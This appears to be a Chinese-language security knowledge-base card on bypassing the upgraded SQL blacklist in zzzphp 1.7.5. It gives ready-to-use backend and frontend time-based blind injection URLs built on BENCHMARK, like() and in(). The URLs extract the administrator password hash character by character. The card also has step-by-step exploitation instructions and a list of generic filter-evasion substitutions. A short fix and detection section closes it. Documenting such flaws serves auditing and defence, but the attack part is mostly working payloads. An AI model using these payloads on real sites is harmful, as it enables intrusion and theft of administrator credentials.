---
id: web-generic-sqli-zzzphp-1-7-5-danger-key-bypass-benchmark-like-in
title: zzzphp 1.7.5 黑名单升级后的时间盲注绕过：htmlspecialchars 禁 <> 改用 like()/in()，sleep 被过滤改用 BENCHMARK，前后台继续拖密码
type: scenario
domain: web
path: web/generic/sqli
technique: blacklist-upgrade-bypass-benchmark-like-in
tags:
- php
- sqli
- mysql
- zzzphp
- blacklist-bypass
- time-based-blind
- benchmark
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: 1.7.5（原文审计版本）
verification:
  verified_by: V1235
  verified_at: '2026-12-14T08:40:59+08:00'
  notes: 已对照原文与26张图片核对；1.7.5 danger_key 新增 htmlspecialchars 与 create/func/symlink/sleep 并放开下划线、like/in 与 BENCHMARK 前后台延时及16位哈希均与原文一致；affected 1.7.5 按原文
url: /docs/web/generic/sqli/web-generic-sqli-zzzphp-1-7-5-danger-key-bypass-benchmark-like-in/
draft: false
kb_aliases:
- zzzphp 1.7.5 SQL 注入
- danger_key 升级绕过
- BENCHMARK 盲注
- like()/in() 替代等号
- htmlspecialchars 后注入
---

## 一句话结论

zzzphp 1.7.5 把 `danger_key()` 升级为先 `htmlspecialchars()`（`<`/`>` 被实体化）、追加过滤 `create/func/symlink/sleep` 但放开了下划线 `_`；攻击者用 `like()`/`in()` 替代被过滤的 `=`/`<>`、用 `BENCHMARK(N*...,hex(...))` 替代 `sleep()`，并借放开的下划线直接写表名、用 `[dbpre]` 表前缀，前后台继续完成时间盲注并拖出管理员密码哈希。

## 原理

- **升级点**：1.7.5 的 `danger_key($s,$type='')` 先 `htmlspecialchars($s)`（1.7.4 没有），危险数组新增 `create/func/symlink/sleep`，同时移除了对 `_` 的过滤。
- **限制与替代**：
  - `htmlspecialchars` 把 `<`/`>` 变成 `&lt;`/`&gt;`，1.7.4 的 `>`/`<` 布尔技巧失效；
  - `sleep` 被过滤，改用 `BENCHMARK(次数, 表达式)`：表达式为真时执行大量运算产生延时；
  - `=` 仍不可用（`explode('=')` 限制），用 `like(数字)` 或 `in(值)` 表达相等；
  - `_` 不再被替换，可以直接写 `zzz_user` 等表名（仍可用 `[dbpre]` 前缀占位）。
- **后台 payload**：`cid=(BENCHMARK(35000000*(ord(mid((select(password)from([dbpre]user)where(uid)in(1)),1,1))like(52)),hex(233333)))`——`where(uid)in(1)` 用括号与 `in` 避开空格与等号，`like(52)` 判断 ASCII 是否等于 52。
- **前台 payload**：1.7.5 前台对 REQUEST_URI 也调用了 `danger_key`，但同样可用 `?news/7+BENCHMARK(7000000*(ord(mid((select(password)from([dbpre]user)where(uid)in(1)),1,1))like(52)),hex(233333))` 绕过。
- **效果**：原文在 1.7.5 前后台均实测 BENCHMARK 延时（约 2.4s），脚本逐位提取出与 1.7.4 相同的 16 位管理员密码哈希。

## 触发条件

- zzzphp 1.7.5（原文审计的最新版）。
- 后台 `geturl()` 或前台路由 `cid` 仍直接拼接 SQL（修复只加黑名单，未参数化）。
- 请求行可发送原始括号/`+`/`[`/`]`/`,` 等字符；MySQL 支持 BENCHMARK。
- 攻击者可带后台会话（后台注入）或直接访问前台。

## 利用步骤

1. 对比 1.7.4/1.7.5 的 `danger_key`，确认 `<>`、`sleep`、`create`、`func`、`symlink` 被禁而 `_` 放开。
2. 在 MySQL 控制台标定 BENCHMARK 次数与延时：`select ... where cid=(BENCHMARK(35000000*(ord(mid(user(),1,1))like(114)),hex(233333)))`。
3. 后台构造 `cid=(BENCHMARK(...))`，前台构造 `?news/7+BENCHMARK(...)`，用 `like(j)` 逐位二分。
4. 取表数据时用 `where(uid)in(1)` 与 `from([dbpre]user)` 避开空格/等号；表名可直接写下划线。
5. 用脚本按位提取 16 位密码哈希。

## PoC

后台：

```text
/adminXXX/?module=content&sid=123&cid=(BENCHMARK(35000000*(ord(mid((select(password)from([dbpre]user)where(uid)in(1)),1,1))like(52)),hex(233333)))
```

前台：

```text
/?news/7+BENCHMARK(7000000*(ord(mid((select(password)from([dbpre]user)where(uid)in(1)),1,1))like(52)),hex(233333))
```

原文实测：`like(114)` 延时约 2.44s、`like(115)` 无延时；前台 `7+BENCHMARK(...)` 延时约 2.44s，脚本跑出 16 位哈希。

## 变体与关联

- 同产品 1.7.4 前后台注入（sleep + `<>` + `[dbpre]`）见关联卡；本卡是"修复只加黑名单"后的二次绕过。
- 通用绕过思路：`sleep`→`benchmark`/`get_lock`/重查询；`=`→`like`/`in`/`between`；`<>`→`like`/`regexp`；空格→括号/注释/`+`。
- 边界：改用参数化查询、黑名单覆盖 `benchmark/mid/ord/like/in`、或对参数做严格数字校验时，本链失效。

## 检测与防御

- **修复**：参数化查询/`intval`；不要依赖黑名单，`danger_key` 升级只是提高门槛。
- **加固**：WAF 规则覆盖 `BENCHMARK(`、`like(`、`in(`、`[dbpre]` 与无空格函数组合；对请求 URI 做长度/字符白名单。
- **检测**：请求中出现 `benchmark(`、`ord(mid(`、`like(数字)`、`where(uid)in(` 等组合；响应时间随参数呈阶梯变化；管理员密码哈希泄露后轮换。
